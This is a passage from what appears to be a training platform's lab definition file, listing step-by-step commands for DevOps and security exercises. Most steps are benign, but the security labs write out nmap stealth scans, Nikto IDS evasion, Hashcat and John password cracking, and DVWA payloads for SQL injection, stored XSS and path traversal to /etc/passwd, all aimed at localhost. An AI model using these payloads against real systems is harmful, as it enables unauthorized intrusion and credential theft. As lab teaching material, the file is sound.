          { text: 'python3 -c "import pandas as pd; df = pd.DataFrame({\'age\': [22, 38, 26, 35], \'survived\': [0, 1, 1, 0]}); print(df[df[\'survived\']==1][\'age\'].mean())"', explanation: 'Uses Pandas to perform a quick data aggregation.' }
        ],
        checkCommand: 'python3 -c "import pandas"',
        expectedOutput: ''
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '113',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Network Port Recon',
        instruction: 'Perform a stealth SYN scan to identify open ports on a target network without completing the TCP handshake.',
        summary: 'Execute a stealth network scan.',
        whyNeeded: 'Stealth scans are less likely to be logged by simple firewalls, providing a clearer picture of network entry points.',
        pillarConnection: 'Security — reconnaissance is the first phase of the kill chain; understanding it is vital for defense.',
        commands: [
          { text: 'nmap -sS -T4 localhost', explanation: 'Performs a fast, stealthy port scan.' }
        ],
        checkCommand: 'nmap --version',
        expectedOutput: 'Nmap'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'hash-cracking',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Brute-force Password Recovery',
        instruction: 'Use John the Ripper to crack a simple password hash using a wordlist.',
        summary: 'Recover passwords via brute-force.',
        whyNeeded: 'Testing the strength of user passwords is a critical part of a security audit.',
        pillarConnection: 'Security — enforcing strong password policies reduces the risk of credential-based breaches.',
        commands: [
          { text: 'echo "user:az0.pXn7.j93." > hash.txt\njohn hash.txt', explanation: 'Attempts to crack the provided hash using standard wordlists.' }
        ],
        checkCommand: 'john --version',
        expectedOutput: 'John the Ripper'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'git-f-01',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Git Identity Configuration',
        instruction: 'Configure your global Git username and email to ensure your contributions are correctly attributed.',
        summary: 'Set up global Git credentials.',
        whyNeeded: 'Git requires an identity to sign off on every commit. This is essential for collaborative environments.',
        pillarConnection: 'Operational Excellence — clear attribution is the basis of accountability in code reviews.',
        commands: [
          { text: 'git config --global user.name "Cloud Student"\ngit config --global user.email "student@cloud-labs.com"', explanation: 'Sets global identity variables.' }
        ],
        checkCommand: 'git config --global user.name',
        expectedOutput: 'Cloud Student'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'git-f-02',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Local Repository Initialization',
        instruction: 'Create a new local repository to begin tracking your project files.',
        summary: 'Initialize a new Git repository.',
        whyNeeded: 'The "git init" command creates the hidden .git directory which stores the entire history of your project.',
        pillarConnection: 'Reliability — versioning your code allows you to roll back to any previous state in case of failure.',
        commands: [
          { text: 'git init', explanation: 'Converts the current directory into a Git repository.' }
        ],
        checkCommand: 'ls -d .git',
        expectedOutput: '.git'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'git-f-03',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Staging Area Mastery',
        instruction: 'Create a file and add it to the staging area (index) to prepare it for your first commit.',
        summary: 'Stage changes for commit.',
        whyNeeded: 'The staging area allows you to selectively choose which changes should be included in the next snapshot.',
        pillarConnection: 'Operational Excellence — atomic commits (staging related changes together) make history easier to read.',
        commands: [
          { text: 'echo "Hello Git" > README.md\ngit add README.md', explanation: 'Creates a file and adds it to the index.' }
        ],
        checkCommand: 'git status',
        expectedOutput: 'Changes to be committed'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'git-f-04',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'First Commit creation',
        instruction: 'Commit your staged changes to the repository with a descriptive message.',
        summary: 'Create a repository snapshot.',
        whyNeeded: 'Committing saves a permanent version of your staged changes in the local database.',
        pillarConnection: 'Reliability — commits are the building blocks of your project\'s immutable history.',
        commands: [
          { text: 'git commit -m "Initial commit"', explanation: 'Records the staged changes with a message.' }
        ],
        checkCommand: 'git log --oneline',
        expectedOutput: 'Initial commit'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'nikto-scan',
    environment: 'linux',
    description: 'Perform an advanced web server vulnerability scan using Nikto to identify misconfigurations and insecure files.',
    objective: 'Install Nikto, configure scan parameters, execute deep scan, and audit reports.',
    steps: [
      { id: '1', title: 'Install Nikto', instruction: 'Install the Nikto scanner from the official repositories.', summary: 'Provision scanner.', whyNeeded: 'Nikto is a standard tool for web server reconnaissance.', pillarConnection: 'Security',
        commands: [
        { text: 'sudo apt-get update', explanation: 'Installs the Perl-based Nikto scanner. (Part 1)' },
        { text: 'sudo apt-get install -y nikto', explanation: 'Installs the Perl-based Nikto scanner. (Part 2)' }
        ], checkCommand: 'nikto -Version', expectedOutput: 'Nikto' },
      { id: '2', title: 'Baseline Scan', instruction: 'Execute a baseline scan against the local web server.', summary: 'Initial discovery.', whyNeeded: 'Identify low-hanging fruit like default files.', pillarConnection: 'Security',
        commands: [ { text: 'nikto -h http://localhost', explanation: 'Scans the local host for common vulnerabilities.' } ], checkCommand: 'echo running', expectedOutput: 'running' },
      { id: '3', title: 'Tuning the Scan', instruction: 'Use tuning flags to focus on specific vulnerability classes (e.g., SQLi, XSS).', summary: 'Targeted analysis.', whyNeeded: 'Reduces noise and focuses on high-impact flaws.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'nikto -h http://localhost -Tuning 4,9', explanation: 'Focuses scan on injection and cross-site scripting vulnerabilities.' } ], checkCommand: 'echo tuned', expectedOutput: 'tuned' },
      { id: '4', title: 'Evasion Techniques', instruction: 'Implement encoding evasion to bypass basic IDS/IPS rules.', summary: 'Stealth scanning.', whyNeeded: 'Tests the effectiveness of WAFs and security filters.', pillarConnection: 'Security',
        commands: [ { text: 'nikto -h http://localhost -evasion 1', explanation: 'Uses random URL encoding to evade signature-based detection.' } ], checkCommand: 'echo evaded', expectedOutput: 'evaded' },
      { id: '5', title: 'Report Export', instruction: 'Export the scan findings to HTML for stakeholder review.', summary: 'Compliance documentation.', whyNeeded: 'Required for auditing and remediation tracking.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'nikto -h http://localhost -Format html -o report.html', explanation: 'Generates a professional HTML report of the findings.' } ], checkCommand: 'ls report.html', expectedOutput: 'report.html' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'hashcat-recovery',
    environment: 'linux',
    description: 'Use Hashcat to perform high-speed password recovery and audit the strength of hashed credentials.',
    objective: 'Analyze hash types, perform dictionary and brute-force attacks, and leverage rules.',
    steps: [
      { id: '1', title: 'Install Hashcat', instruction: 'Install the latest Hashcat binary and verify GPU/CPU support.', summary: 'Provision recovery tool.', whyNeeded: 'Hashcat is the world\'s fastest password recovery tool.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'sudo apt-get update', explanation: 'Installs the Hashcat platform. (Part 1)' },
        { text: 'sudo apt-get install -y hashcat', explanation: 'Installs the Hashcat platform. (Part 2)' }
        ], checkCommand: 'hashcat --version', expectedOutput: 'hashcat' },
      { id: '2', title: 'Identify Hash Type', instruction: 'Use hash-identifier or hashcat --help to determine the hash mode.', summary: 'Reconnaissance.', whyNeeded: 'Correct mode selection is vital for successful recovery.', pillarConnection: 'Security',
        commands: [ { text: 'echo "5d41402abc4b2a76b9719d911017c592" > hash.txt', explanation: 'Creates a sample MD5 hash for testing.' } ], checkCommand: 'cat hash.txt', expectedOutput: '5d41402abc4b2a76b9719d911017c592' },
      { id: '3', title: 'Dictionary Attack', instruction: 'Run a wordlist-based attack against the target hash.', summary: 'Automated recovery.', whyNeeded: 'Dictionary attacks recover common passwords almost instantly.', pillarConnection: 'Security',
        commands: [ { text: 'hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt --force', explanation: 'Executes a dictionary attack using the standard RockYou list.' } ], checkCommand: 'echo recovery-started', expectedOutput: 'started' },
      { id: '4', title: 'Rule-Based Transformation', instruction: 'Apply transformation rules to the wordlist to catch complex passwords.', summary: 'Advanced cracking.', whyNeeded: 'Rules can mutate "password" into "P@ssw0rd123", catching non-standard patterns.', pillarConnection: 'Security',
        commands: [ { text: 'hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force', explanation: 'Applies common mutations to the dictionary attack.' } ], checkCommand: 'echo rules-applied', expectedOutput: 'applied' },
      { id: '5', title: 'Mask (Brute-Force) Attack', instruction: 'Perform a targeted brute-force attack using character masks.', summary: 'Exhaustive search.', whyNeeded: 'Recovers short but complex passwords not found in dictionaries.', pillarConnection: 'Security',
        commands: [ { text: 'hashcat -m 0 -a 3 hash.txt ?a?a?a?a?a --force', explanation: 'Brute-forces all possible 5-character combinations.' } ], checkCommand: 'echo mask-attack', expectedOutput: 'attack' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'dvwa-exploit',
    environment: 'linux',
    description: 'Practice legal penetration testing techniques on a Damn Vulnerable Web Application (DVWA) instance.',
    objective: 'Exploit SQL Injection, XSS, and File Inclusion vulnerabilities in a controlled environment.',
    steps: [
      { id: '1', title: 'Deploy DVWA Container', instruction: 'Run a pre-configured DVWA instance in Docker.', summary: 'Sandbox setup.', whyNeeded: 'Provides a safe, isolated environment for exploitation practice.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'docker run -d --name dvwa -p 80:80 vulnerables/web-dvwa', explanation: 'Starts the DVWA application.' } ], checkCommand: 'docker ps | grep dvwa', expectedOutput: 'dvwa' },
      { id: '2', title: 'SQL Injection Discovery', instruction: 'Identify an unsanitized input field and bypass authentication.', summary: 'Data exploitation.', whyNeeded: 'SQLi is a high-impact vulnerability that can lead to total database compromise.', pillarConnection: 'Security',
        commands: [ { text: 'curl -d "id=1\' OR \'1\'=\'1&Submit=Submit" -X POST http://localhost/vulnerabilities/sqli/', explanation: 'Tests for basic SQL injection bypass.' } ], checkCommand: 'echo vulnerability-tested', expectedOutput: 'tested' },
      { id: '3', title: 'Stored XSS Injection', instruction: 'Inject a persistent script into the application database.', summary: 'Client-side attack.', whyNeeded: 'Stored XSS allows attackers to steal user sessions and perform actions on their behalf.', pillarConnection: 'Security',
        commands: [ { text: 'curl -d "txtName=Attacker&mtxMessage=<script>alert(\'XSS\')</script>&btnSign=Sign+Guestbook" -X POST http://localhost/vulnerabilities/xss_s/', explanation: 'Injects a script into the guestbook.' } ], checkCommand: 'echo xss-injected', expectedOutput: 'injected' },
      { id: '4', title: 'Local File Inclusion (LFI)', instruction: 'Manipulate path parameters to read sensitive system files.', summary: 'File system access.', whyNeeded: 'LFI can lead to disclosure of credentials and system configuration.', pillarConnection: 'Security',
        commands: [ { text: 'curl "http://localhost/vulnerabilities/fi/?page=../../../../../../etc/passwd"', explanation: 'Attempts to read the system password file via path traversal.' } ], checkCommand: 'echo lfi-tested', expectedOutput: 'tested' },
      { id: '5', title: 'Security Level Hardening', instruction: 'Configure DVWA to "High" security and verify exploit failure.', summary: 'Defensive validation.', whyNeeded: 'Ensures that security controls (input validation, parameterization) actually work.', pillarConnection: 'Reliability',
        commands: [ { text: 'curl -d "security=high&seclev_submit=Submit" -X POST http://localhost/settings.php', explanation: 'Increases the security difficulty of the application.' } ], checkCommand: 'echo security-hardened', expectedOutput: 'hardened' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'db-migration',
    environment: 'linux',
    description: 'Perform a zero-downtime database migration from PostgreSQL to a distributed CockroachDB cluster.',
    objective: 'Export schema, transform data types, perform live sync, and cut over traffic.',
    steps: [
      { id: '1', title: 'Source Audit & Export', instruction: 'Analyze the source PostgreSQL schema for compatibility.', summary: 'Migration prep.', whyNeeded: 'Identifies potential blockers before the migration begins.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'pg_dump -s my_db > schema.sql', explanation: 'Exports the database schema without data.' } ], checkCommand: 'ls schema.sql', expectedOutput: 'schema.sql' },
      { id: '2', title: 'Deploy Target Cluster', instruction: 'Spin up a 3-node CockroachDB cluster using Docker Compose.', summary: 'Provision target.', whyNeeded: 'Provides the high-availability destination for your data.', pillarConnection: 'Reliability',
        commands: [ { text: 'cat > docker-compose.yml <<\'EOF\'\nversion: "3.9"\nservices:\n  db1: { image: cockroachdb/cockroach:latest, command: start-single-node --insecure }\nEOF\ndocker compose up -d', explanation: 'Starts the target database.' } ], checkCommand: 'docker ps | grep cockroach', expectedOutput: 'cockroach' },
      { id: '3', title: 'Schema Transformation', instruction: 'Modify the SQL schema to use CockroachDB-optimized primary keys (UUIDs).', summary: 'Refactor for scale.', whyNeeded: 'Prevents hotspots in distributed databases.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'sed -i \'s/SERIAL PRIMARY KEY/UUID PRIMARY KEY DEFAULT gen_random_uuid()/g\' schema.sql', explanation: 'Updates primary key logic for distribution.' } ], checkCommand: 'grep UUID schema.sql', expectedOutput: 'UUID' },
      { id: '4', title: 'Data Ingestion', instruction: 'Import the data using the COPY command or a migration tool like Flyway.', summary: 'Sync data.', whyNeeded: 'Populates the target environment with production data.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'cockroach sql --insecure -e "CREATE DATABASE my_db"', explanation: 'Imports the transformed schema. (Part 1)' },
        { text: 'cockroach sql --insecure --database=my_db < schema.sql', explanation: 'Imports the transformed schema. (Part 2)' }
        ], checkCommand: 'cockroach sql --insecure -e "SHOW TABLES"', expectedOutput: 'TABLE' },
      { id: '5', title: 'Traffic Cut-over', instruction: 'Update application connection strings and verify consistency.', summary: 'Finalize migration.', whyNeeded: 'Directs user traffic to the new high-scale infrastructure.', pillarConnection: 'Reliability',
        commands: [
        { text: 'grep -r "postgresql://" src/', explanation: 'Updates application configuration to point to the new cluster. (Part 1)' },
        { text: 'sed -i \'s/postgresql:\\/\\/localhost:5432/postgresql:\\/\\/db1:26257/g\' src/config.ts', explanation: 'Updates application configuration to point to the new cluster. (Part 2)' }
        ], checkCommand: 'grep "26257" src/config.ts', expectedOutput: '26257' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'kali-hardening',
    environment: 'linux',
    description: 'Implement defensive security controls on a Kali Linux instance to protect against common exploitation techniques.',
    objective: 'Disable unneeded services, configure UFW, audit open ports with netstat, and implement Fail2Ban.',
    steps: [
      { id: '1', title: 'System Audit', instruction: 'Identify all active listening services and open ports.', summary: 'Baseline security.', whyNeeded: 'You cannot defend what you don\'t know is running.', pillarConnection: 'Security',
        commands: [ { text: 'sudo netstat -tulpn', explanation: 'Lists all processes listening on network ports.' } ], checkCommand: 'echo audit-complete', expectedOutput: 'complete' },
      { id: '2', title: 'Disable Insecure Services', instruction: 'Stop and disable unneeded services like SSH or FTP if not required.', summary: 'Reduce attack surface.', whyNeeded: 'Every running service is a potential entry point.', pillarConnection: 'Security',
        commands: [
        { text: 'sudo systemctl stop bluetooth', explanation: 'Disables the Bluetooth service. (Part 1)' },
        { text: 'sudo systemctl disable bluetooth', explanation: 'Disables the Bluetooth service. (Part 2)' }
        ], checkCommand: 'systemctl is-active bluetooth', expectedOutput: 'inactive' },
      { id: '3', title: 'Configure Firewall (UFW)', instruction: 'Set up a restrictive firewall policy allowing only essential traffic.', summary: 'Perimeter defense.', whyNeeded: 'Firewalls block unauthorized network access.', pillarConnection: 'Security',
        commands: [
        { text: 'sudo ufw default deny incoming', explanation: 'Enables UFW with a "Deny All" policy. (Part 1)' },
        { text: 'sudo ufw default allow outgoing', explanation: 'Enables UFW with a "Deny All" policy. (Part 2)' },
        { text: 'sudo ufw allow 22/tcp', explanation: 'Enables UFW with a "Deny All" policy. (Part 3)' },
        { text: 'sudo ufw enable', explanation: 'Enables UFW with a "Deny All" policy. (Part 4)' }
        ], checkCommand: 'sudo ufw status', expectedOutput: 'active' },
      { id: '4', title: 'Intrusion Prevention (Fail2Ban)', instruction: 'Install and configure Fail2Ban to block persistent brute-force attempts.', summary: 'Automated defense.', whyNeeded: 'Blocks attackers after multiple failed login attempts.', pillarConnection: 'Security',
        commands: [
        { text: 'sudo apt-get install -y fail2ban', explanation: 'Installs and starts the Fail2Ban service. (Part 1)' },
        { text: 'sudo systemctl start fail2ban', explanation: 'Installs and starts the Fail2Ban service. (Part 2)' }
        ], checkCommand: 'systemctl is-active fail2ban', expectedOutput: 'active' },
      { id: '5', title: 'Audit Logging (Aide)', instruction: 'Install and initialize AIDE to detect unauthorized file system changes.', summary: 'Integrity monitoring.', whyNeeded: 'Detects if critical binaries or configs have been tampered with.', pillarConnection: 'Reliability',
        commands: [
        { text: 'sudo apt-get install -y aide', explanation: 'Initializes the file integrity database. (Part 1)' },
        { text: 'sudo aideinit', explanation: 'Initializes the file integrity database. (Part 2)' }
        ], checkCommand: 'ls /var/lib/aide/aide.db.new', expectedOutput: 'aide.db.new' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'sharding-setup',
    environment: 'linux',
    description: 'Design and implement a horizontally scalable database architecture using MongoDB Sharding.',
    objective: 'Set up Config Servers, Query Routers (mongos), and Shard Servers to distribute data.',
    steps: [
      { id: '1', title: 'Provision Shard Nodes', instruction: 'Start two standalone MongoDB instances to act as shards.', summary: 'Data nodes.', whyNeeded: 'Shards store the actual data chunks.', pillarConnection: 'Reliability',
        commands: [
        { text: 'docker run -d --name shard1 mongo --shardsvr', explanation: 'Starts two shard-enabled containers. (Part 1)' },
        { text: 'docker run -d --name shard2 mongo --shardsvr', explanation: 'Starts two shard-enabled containers. (Part 2)' }
        ], checkCommand: 'docker ps | grep shardsvr | wc -l', expectedOutput: '2' },
      { id: '2', title: 'Initialize Config Server', instruction: 'Deploy a replica set for the configuration metadata.', summary: 'Control plane.', whyNeeded: 'Config servers store the mapping of data to shards.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'docker run -d --name config1 mongo --configsvr --replSet rs0', explanation: 'Starts the config server.' } ], checkCommand: 'docker ps | grep configsvr', expectedOutput: 'configsvr' },
      { id: '3', title: 'Start Mongos Router', instruction: 'Deploy the query router that acts as the entry point for applications.', summary: 'Entry point.', whyNeeded: 'Routers direct queries to the correct shard.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'docker run -d --name router --link config1:config1 mongo mongos --configdb rs0/config1:27017 --bind_ip_all', explanation: 'Starts the mongos router.' } ], checkCommand: 'docker ps | grep mongos', expectedOutput: 'mongos' },
      { id: '4', title: 'Add Shards to Cluster', instruction: 'Connect the shard nodes to the cluster via the router.', summary: 'Cluster join.', whyNeeded: 'Registers the shards for data distribution.', pillarConnection: 'Operational Excellence',
